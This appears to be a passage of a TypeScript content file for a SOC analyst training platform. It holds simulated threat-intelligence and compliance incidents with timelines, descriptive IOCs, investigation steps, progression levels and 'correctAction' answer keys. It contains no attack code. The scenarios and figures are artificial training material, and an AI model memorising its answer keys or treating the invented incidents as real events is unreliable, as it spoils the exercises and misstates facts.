      frameworks: ['MITRE ATT&CK T1071.001', 'CERT-In Mandatory Reporting', 'NIST CSF DE.AE-2', 'ISO 27001 A.16.1.2'],
      certAlignment: ['CySA+ CS0-003', 'CEH v12', 'CompTIA Security+']
    },
    {
      id: 'TI-INC-002',
      title: 'Zero-Day Vulnerability in Enterprise VPN — Active Exploitation',
      severity: 'critical' as const,
      category: 'Vulnerability Intelligence',
      mitreTactic: 'Initial Access',
      mitreId: 'T1190',
      description: 'Threat intel feed reports active exploitation of zero-day in your VPN vendor (CVE-2024-XXXX, CVSS 9.8). No patch available. Exploit code published on underground forums. Your organization runs the vulnerable version.',
      timeline: [
        { time: '14:00', event: 'Commercial TI feed: Zero-day CVE-2024-XXXX in VPN vendor, active exploitation', source: 'CrowdStrike' },
        { time: '14:05', event: 'Vendor advisory confirms vulnerability, no patch yet, mitigation available', source: 'Vendor Advisory' },
        { time: '14:10', event: 'Asset check: VPN-GW-01 and VPN-GW-02 running vulnerable version 8.3.2', source: 'CMDB' },
        { time: '14:15', event: 'Exploit code found on dark web forum targeting financial sector', source: 'Dark Web Monitor' },
        { time: '14:20', event: 'Scanning activity detected targeting VPN ports from 5 source IPs', source: 'Firewall' }
      ],
      investigationSteps: [
        { step: 1, action: 'Confirm vulnerability applicability to your environment', tool: 'CMDB + Vulnerability Scanner', expected: 'Both VPN gateways running vulnerable version', hint: 'Check exact version numbers against vendor advisory' },
        { step: 2, action: 'Review VPN access logs for signs of exploitation', tool: 'SIEM', expected: 'Check for anomalous authentication or unusual POST requests to VPN', hint: 'Look for exploitation indicators mentioned in the advisory' },
        { step: 3, action: 'Implement vendor-recommended mitigations', tool: 'Change Management', expected: 'Apply WAF rules, restrict VPN access to known IP ranges, enable MFA', hint: 'Emergency change — document risk acceptance for any service disruption' },
        { step: 4, action: 'Create detection rules for exploitation attempts', tool: 'SIEM + IDS', expected: 'Signature-based detection for known exploit patterns', hint: 'Use IOCs from threat intel to create specific detection rules' }
      ],
      iocs: [
        { type: 'CVE', value: 'CVE-2024-XXXX', context: 'Zero-day — CVSS 9.8, pre-auth RCE in VPN appliance' },
        { type: 'IP', value: '5 scanning IPs', context: 'Active reconnaissance targeting VPN infrastructure globally' },
        { type: 'Pattern', value: 'Anomalous POST to /api/v1/auth', context: 'Exploitation attempt signature from vendor advisory' }
      ],
      correctAction: 'Implement vendor mitigations immediately (WAF rules, IP restriction). Monitor VPN logs 24/7 for exploitation attempts. Brief leadership on risk of zero-day with no patch. Prepare contingency plan for VPN service disruption. Track vendor patch release timeline. Report to CERT-In if exploitation confirmed.',
      wrongActions: [
        'Waiting for the official patch before taking any action',
        'Assuming your VPN is not being targeted because you are a small organization',
        'Only monitoring without implementing available mitigations',
        'Not informing leadership about the zero-day risk exposure'
      ],
      businessImpact: 'Zero-day in perimeter security device with no patch. If exploited: attacker gains pre-authentication remote code execution on VPN gateway — direct access to internal network. All remote workforce connectivity at risk. Estimated downtime cost: ₹15 Lakh/hour. Regulatory reporting mandatory if exploitation confirmed.',
      frameworks: ['NIST CSF RS.MI-3', 'CERT-In Zero-Day Reporting', 'ISO 27001 A.12.6.1', 'CIS Control 7'],
      certAlignment: ['CySA+ CS0-003', 'CompTIA Security+', 'CISSP Domain 6']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand threat intelligence lifecycle and IOC types', tasks: ['Study IOC types (IP, domain, hash, URL, email)', 'Learn STIX/TAXII standards', 'Understand threat actor profiling', 'Review MITRE ATT&CK framework'], unlockCriteria: 'Complete reading' },
    { level: 'do', label: 'DO', description: 'Perform IOC lookups and enrichment', tasks: ['Look up suspicious IP in threat intel feeds', 'Check file hash against malware databases', 'Review threat actor profile', 'Map IOC to MITRE ATT&CK technique'], unlockCriteria: 'Complete guided lookups' },
    { level: 'practise', label: 'PRACTISE', description: 'Use threat intel for proactive hunting', tasks: ['Create threat hunting hypothesis from intel report', 'Search SIEM for IOCs from latest threat briefing', 'Analyze campaign targeting your industry sector', 'Write threat intelligence brief'], unlockCriteria: 'Complete 3 hunting exercises' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build threat intelligence workflows', tasks: ['Configure automated IOC feed ingestion', 'Create SIEM enrichment rule using TI data', 'Design threat intelligence sharing workflow', 'Build sector-specific threat dashboard'], unlockCriteria: 'Deploy 1 TI workflow' },
    { level: 'excel', label: 'EXCEL', description: 'Strategic threat intelligence operations', tasks: ['Produce strategic threat landscape report', 'Design TI-driven detection engineering', 'Create executive threat briefing', 'Develop TI maturity roadmap'], unlockCriteria: 'Score 90%+' }
  ],
  frameworks: [
    { name: 'MITRE ATT&CK', controls: ['All Tactics & Techniques', 'Threat Actor Profiles', 'Campaign Tracking'], relevance: 'Primary framework for TTP classification' },
    { name: 'NIST CSF', controls: ['DE.AE-2 (Analyzed Events)', 'ID.RA-2 (Threat Intelligence)'], relevance: 'Threat intel feeds the Identify and Detect functions' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 1: Threats, Attacks, Vulnerabilities'] },
    { name: 'CEH', examCode: 'v12', domains: ['Module 2: Footprinting & Reconnaissance'] },
    { name: 'CySA+', examCode: 'CS0-003', domains: ['Domain 1: Threat & Vulnerability Management'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│          THREAT INTELLIGENCE FEEDS                   │
├─────────────────────────────────────────────────────┤
│                                                      │
│  ┌─────────┐  ┌──────────┐  ┌──────────┐            │
│  │ Open    │  │Commercial│  │Government│            │
│  │ Source  │  │  Feeds   │  │  (CERT)  │            │
│  └────┬────┘  └────┬─────┘  └────┬─────┘            │
│       └────────────┼─────────────┘                   │
│                    ▼                                 │
│         ┌──────────────────┐                         │
│         │  TIP (Normalize) │                         │
│         │  STIX/TAXII      │                         │
│         └────────┬─────────┘                         │
│                  │                                   │
│       ┌──────────┼──────────┐                        │
│       ▼          ▼          ▼                        │
│   ┌──────┐  ┌──────┐  ┌──────┐                      │
│   │ SIEM │  │ EDR  │  │  FW  │                      │
│   │Enrich│  │Block │  │Block │                      │
│   └──────┘  └──────┘  └──────┘                      │
│                                                      │
│  Active IOCs: 45,231                                 │
│  Feeds: 8 sources | Updated: 15 min ago             │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Active IOCs', value: '45,231', target: 'N/A', status: 'good' },
    { name: 'Feeds Active', value: '8/8', target: '8/8', status: 'good' },
    { name: 'IOC Matches Today', value: '23', target: 'N/A', status: 'warning' },
    { name: 'Feed Freshness', value: '15 min', target: '< 30 min', status: 'good' },
    { name: 'FP Reduction', value: '34%', target: '> 30%', status: 'good' },
    { name: 'Hunting Queries', value: '12', target: 'N/A', status: 'good' }
  ],
  correlationRules: []
};

const complianceContent: SOCToolContent = {
  toolId: 'compliance',
  fiveW1H: {
    what: 'GRC (Governance, Risk, and Compliance) Engine — unified platform tracking regulatory obligations, compliance controls, risk assessments, audit findings, and evidence collection across CERT-In, DPDP Act 2023, ISO 27001, PCI DSS, NIST CSF, and MITRE ATT&CK frameworks.',
    why: 'Security without compliance is incomplete. When a data breach occurs, the technical response is only half the battle. DPDP Act requires notification within 72 hours. CERT-In mandates reporting within 6 hours. PCI DSS requires specific evidence preservation. GRC ensures these obligations are met, preventing regulatory fines that can reach ₹250 Crore under DPDP Act.',
    who: 'GRC Officer: Control management, audit coordination. SOC Analyst: Evidence collection during incidents. Legal: Regulatory notification coordination. CISO: Risk acceptance decisions, board reporting. Auditor: Control assessment, evidence review.',
    when: 'Continuous: Compliance monitoring and control status tracking. Incident-triggered: Regulatory notification timers start immediately. Scheduled: Quarterly risk assessments, annual audits. Ad-hoc: Board reporting, regulatory inquiries.',
    where: 'GRC platform integrated with: SIEM (incident evidence), IAM (access reviews), Asset CMDB (scope), Ticketing (remediation tracking), Document Management (policies, procedures).',
    how: 'Framework Selection → Control Mapping → Current State Assessment → Gap Analysis → Remediation Planning → Evidence Collection → Continuous Monitoring → Audit Readiness → Reporting → Improvement Cycle.'
  },
  incidents: [
    {
      id: 'GRC-INC-001',
      title: 'Data Breach Triggers Multi-Framework Compliance Response',
      severity: 'critical' as const,
      category: 'Regulatory Compliance Emergency',
      mitreTactic: 'Impact',
      mitreId: 'T1567',
      description: 'Confirmed data breach: 50,000 customer records (including Aadhaar, PAN, bank details) exfiltrated to external cloud storage. DPDP Act 72-hour notification clock starts now. CERT-In 6-hour mandatory reporting triggered. PCI DSS incident response procedures activated. ISO 27001 nonconformity raised.',
      timeline: [
        { time: '10:00', event: 'SOC confirms data exfiltration — 50,000 records to external Google Drive', source: 'DLP + SIEM' },
        { time: '10:05', event: 'DPDP Act 72-hour notification timer STARTS', source: 'GRC Engine' },
        { time: '10:05', event: 'CERT-In 6-hour mandatory reporting timer STARTS', source: 'GRC Engine' },
        { time: '10:15', event: 'Data classification: Aadhaar (sensitive PII), PAN, bank account numbers', source: 'Data Classification' },
        { time: '10:30', event: 'PCI DSS incident response activated — payment card data in breach scope', source: 'GRC Engine' },
        { time: '10:45', event: 'Legal team notified, board briefing scheduled', source: 'Legal' },
        { time: '11:00', event: 'ISO 27001 A.16.1.5 nonconformity logged', source: 'GRC Engine' }
      ],
      investigationSteps: [
        { step: 1, action: 'Classify the breach under all applicable frameworks', tool: 'GRC Dashboard', expected: 'DPDP Act, CERT-In, PCI DSS, ISO 27001 all triggered', hint: 'Aadhaar = DPDP, payment data = PCI DSS, any breach = CERT-In + ISO' },
        { step: 2, action: 'Start all regulatory notification timers', tool: 'Compliance Timer', expected: 'CERT-In: 6h, DPDP: 72h, PCI DSS: 72h, Insurance: 48h', hint: 'CERT-In is the most urgent — only 6 hours' },
        { step: 3, action: 'Prepare CERT-In mandatory incident report', tool: 'Report Builder', expected: 'Complete report with incident type, affected systems, data scope, containment status', hint: 'CERT-In requires: incident type, systems affected, suspected cause, remediation steps' },
        { step: 4, action: 'Collect and preserve evidence for all frameworks', tool: 'Evidence Repository', expected: 'Forensic images, logs, DLP alerts, access records — chain of custody maintained', hint: 'Evidence must be court-admissible — maintain chain of custody documentation' }
      ],
      iocs: [
        { type: 'Data', value: '50,000 records', context: 'Aadhaar, PAN, bank details — multi-regulation breach scope' },
        { type: 'Destination', value: 'drive.google.com', context: 'Personal cloud storage — unauthorized data transfer destination' },
        { type: 'Timer', value: '6 hours / 72 hours', context: 'CERT-In mandatory reporting / DPDP Act notification deadlines' }
      ],
      correctAction: 'Immediately start all compliance timers. Prepare CERT-In report (6h deadline). Notify Data Protection Board under DPDP Act (72h). Activate PCI DSS incident response plan. Preserve all evidence with chain of custody. Brief legal team and board. Engage forensics firm. Prepare customer notification communications. Document everything for regulatory audit.',
      wrongActions: [
        'Focusing only on technical containment without starting compliance timers',
        'Waiting to "fully investigate" before notifying CERT-In (6h deadline is absolute)',
        'Not recognizing PCI DSS applicability because "it is only Indian regulations"',
        'Deleting logs to "clean up" instead of preserving as evidence'
      ],
      businessImpact: 'Multi-framework regulatory emergency. DPDP Act: fine up to ₹250 Crore for non-compliance. CERT-In: criminal penalties for failure to report within 6 hours. PCI DSS: potential loss of card processing privileges. ISO 27001: certification at risk. Customer trust: catastrophic damage. Insurance: coverage contingent on timely notification. Estimated total cost: ₹50-500 Crore including fines, remediation, and reputation damage.',
      frameworks: ['DPDP Act Section 8', 'CERT-In 6-Hour Rule', 'PCI DSS Req 12.10', 'ISO 27001 A.16.1.5', 'IT Act Section 43A'],
      certAlignment: ['CISSP Domain 1', 'CISA', 'CompTIA Security+']
    },
    {
      id: 'GRC-INC-002',
      title: 'ISO 27001 Surveillance Audit — Critical Nonconformities Found',
      severity: 'high' as const,
      category: 'Audit & Compliance Failure',
      mitreTactic: 'Defense Evasion',
      mitreId: 'T1562',
      description: 'Annual ISO 27001 surveillance audit identified 3 major nonconformities: logging disabled on 12 servers, access reviews not performed for 6 months, and incident response plan not tested in 14 months. Certification suspension risk if not remediated within 30 days.',
      timeline: [
        { time: 'Day 1', event: 'External auditor begins ISO 27001 surveillance audit', source: 'Audit Schedule' },
        { time: 'Day 2', event: 'Finding 1: A.12.4.1 — Event logging disabled on 12 production servers', source: 'Auditor' },
        { time: 'Day 2', event: 'Finding 2: A.9.2.5 — Access reviews not performed since 6 months', source: 'Auditor' },
        { time: 'Day 3', event: 'Finding 3: A.16.1.5 — IR plan tested 14 months ago (annual requirement)', source: 'Auditor' },
        { time: 'Day 3', event: 'Auditor issues CAR (Corrective Action Report) — 30-day remediation deadline', source: 'Auditor' },
        { time: 'Day 3', event: 'Certification body notified — suspension review in 45 days', source: 'Certification Body' }
      ],
      investigationSteps: [
        { step: 1, action: 'Review audit findings and classify severity', tool: 'GRC Dashboard', expected: '3 major nonconformities — certification at risk', hint: 'Major nonconformities require root cause analysis and corrective action plan' },
        { step: 2, action: 'Perform root cause analysis for each finding', tool: 'RCA Template', expected: 'Logging: config drift after migration. Access reviews: process owner left. IR test: budget cut.', hint: 'Root cause should address WHY the control failed, not just WHAT happened' },
        { step: 3, action: 'Create corrective action plan with owners and deadlines', tool: 'Remediation Tracker', expected: 'Each finding has: owner, action items, evidence required, deadline', hint: 'Actions must be completable within 30 days — prioritize accordingly' },
        { step: 4, action: 'Implement fixes and collect evidence', tool: 'Evidence Repository', expected: 'Re-enable logging, complete access reviews, schedule IR tabletop', hint: 'Document everything — the auditor will verify evidence during follow-up' }
      ],
      iocs: [
        { type: 'Finding', value: 'A.12.4.1 — Logging Disabled', context: '12 servers without event logging — blind spots in detection coverage' },
        { type: 'Finding', value: 'A.9.2.5 — Access Reviews', context: '6 months overdue — orphaned accounts, privilege creep risk' },
        { type: 'Finding', value: 'A.16.1.5 — IR Plan Testing', context: '14 months since last test — response capability unverified' }
      ],
      correctAction: 'Accept audit findings professionally. Perform root cause analysis within 5 days. Create corrective action plan with specific owners and deadlines. Re-enable logging on all 12 servers immediately. Schedule emergency access review. Plan IR tabletop exercise within 2 weeks. Provide weekly progress updates to certification body. Document all evidence meticulously.',
      wrongActions: [
        'Arguing with the auditor about finding severity',
        'Treating this as a paperwork exercise without fixing underlying issues',
        'Only fixing the 3 specific findings without checking for similar gaps',
        'Rushing fixes without proper documentation (auditor needs evidence)'
      ],
      businessImpact: 'ISO 27001 certification at risk — 30-day remediation deadline. Certification suspension impacts: customer contracts requiring ISO compliance, insurance coverage, competitive positioning, regulatory standing. Many enterprise clients require ISO 27001 for vendor qualification — potential loss of key accounts. Estimated business impact of suspension: ₹5-25 Crore in lost contracts.',
      frameworks: ['ISO 27001 Annex A', 'ISO 27001 Clause 10.1', 'NIST CSF', 'CIS Controls'],
      certAlignment: ['CISA', 'CISSP Domain 1', 'ISO 27001 Lead Auditor']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand regulatory frameworks and compliance obligations', tasks: ['Study CERT-In mandatory reporting requirements', 'Learn DPDP Act 2023 obligations', 'Understand ISO 27001 Annex A controls', 'Review PCI DSS requirements'], unlockCriteria: 'Complete reading' },
    { level: 'do', label: 'DO', description: 'Navigate compliance dashboards and collect evidence', tasks: ['Review compliance control status dashboard', 'Collect evidence for a specific control', 'Start a CERT-In 6-hour notification timer', 'Map an incident to affected frameworks'], unlockCriteria: 'Complete guided tasks' },
    { level: 'practise', label: 'PRACTISE', description: 'Perform compliance activities independently', tasks: ['Conduct gap analysis for ISO 27001 section', 'Prepare DPDP breach notification document', 'Execute compliance evidence collection workflow', 'Create risk assessment report'], unlockCriteria: 'Complete 3 compliance tasks' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build compliance monitoring workflows', tasks: ['Design automated compliance evidence collection', 'Create regulatory notification playbook', 'Build compliance dashboard for CISO', 'Implement continuous control monitoring'], unlockCriteria: 'Deploy 1 compliance workflow' },
    { level: 'excel', label: 'EXCEL', description: 'Strategic compliance and risk management', tasks: ['Handle multi-framework audit under time pressure', 'Produce board-ready risk report', 'Design compliance automation strategy', 'Navigate regulatory inquiry simulation'], unlockCriteria: 'Score 90%+' }
  ],
  frameworks: [
    { name: 'CERT-In', controls: ['6-hour incident reporting', 'Log retention requirements', 'Incident classification'], relevance: 'Indian regulatory body — mandatory for all organizations' },
    { name: 'DPDP Act 2023', controls: ['Section 8 (Breach Notification)', 'Data Fiduciary obligations', 'Consent management'], relevance: 'Indian data protection law — fines up to ₹250 Crore' },
    { name: 'ISO 27001', controls: ['Annex A (114 controls)', 'Risk Assessment methodology', 'Statement of Applicability'], relevance: 'International standard for information security management' },
    { name: 'PCI DSS', controls: ['12 Requirements', 'Quarterly scans', 'Annual assessment'], relevance: 'Mandatory for organizations handling payment card data' },
    { name: 'NIST CSF', controls: ['Identify, Protect, Detect, Respond, Recover', 'Implementation Tiers', 'Profile creation'], relevance: 'US framework widely adopted globally' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 5: Security Program Management'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 1: Security & Risk Management'] },
    { name: 'CISA', examCode: 'ISACA', domains: ['Domain 2: IT Governance & Management'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│          COMPLIANCE DASHBOARD                        │
├─────────────────────────────────────────────────────┤
│                                                      │
│  Framework     Status    Controls   Score            │
│  ──────────    ──────    ────────   ─────            │
│  CERT-In       ✅ Active  8/8       100%             │
│  DPDP 2023     ⚠ Partial  12/15     80%             │
│  ISO 27001     ✅ Active  102/114   89%              │
│  PCI DSS       ⚠ Partial  10/12     83%             │
│  NIST CSF      ✅ Active  85/98     87%              │
│  MITRE ATT&CK  ⚠ Gaps    145/201   72%             │
│                                                      │
│  ┌─────────────────────────────────────┐             │
│  │ ⏱ ACTIVE TIMERS                    │             │
│  │ CERT-In Report Due: 4h 23m         │             │
│  │ DPDP Notification: 68h 15m         │             │
│  │ PCI Quarterly Scan: 12 days        │             │
│  └─────────────────────────────────────┘             │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Overall Compliance', value: '87%', target: '> 90%', status: 'warning' },
    { name: 'Open Findings', value: '14', target: '< 10', status: 'warning' },
    { name: 'CERT-In Compliance', value: '100%', target: '100%', status: 'good' },
    { name: 'DPDP Readiness', value: '80%', target: '> 90%', status: 'warning' },
    { name: 'ATT&CK Coverage', value: '72%', target: '> 80%', status: 'critical' },
    { name: 'Audit Findings (Open)', value: '6', target: '0', status: 'warning' }
  ],
  correlationRules: []
};

// ============================================================================
// EXPORT ALL CONTENT
// ============================================================================
export const SOC_TOOL_CONTENT: Record<SOCToolType, SOCToolContent> = {
  siem: siemContent,
  edr: edrContent,
  ndr: ndrContent,
  soar: soarContent,
  asset_mgmt: assetContent,
  threat_intel: threatIntelContent,
  compliance: complianceContent
};

export const getToolContent = (toolId: SOCToolType): SOCToolContent => {
  return SOC_TOOL_CONTENT[toolId];
};
